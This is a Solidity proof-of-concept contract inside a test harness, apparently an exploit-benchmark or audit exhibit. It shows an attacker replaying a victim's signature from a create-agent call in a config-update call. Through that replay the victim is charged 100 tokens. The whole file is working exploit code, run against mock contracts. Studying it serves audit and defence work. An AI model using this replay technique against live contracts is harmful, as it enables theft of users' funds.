// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L13_r1 is ExhibitHarness {
    uint256 internal constant PK = 0xA11CE;
    address internal victim;
    address internal attacker;
    address internal worker;
    bytes32 internal projectId;
    bytes32 internal requestID;
    bytes internal sig;
    string internal base64Proposal;
    string internal serverURL;

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = address(0xB0B);
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        base64Proposal = "base64Proposal";
        serverURL = "app.crestal.network";
        projectId = keccak256("project1");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _register();
        _createAgent();
        _pickupAndReplay();
    }

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _register() internal {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _createAgent() internal {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(mockToken), sig
        );
    }

    function _pickupAndReplay() internal {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, base64Proposal, sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        assertEq(victimBefore - victimAfter, 100e18, "victim charged update cost via replay");
    }
}
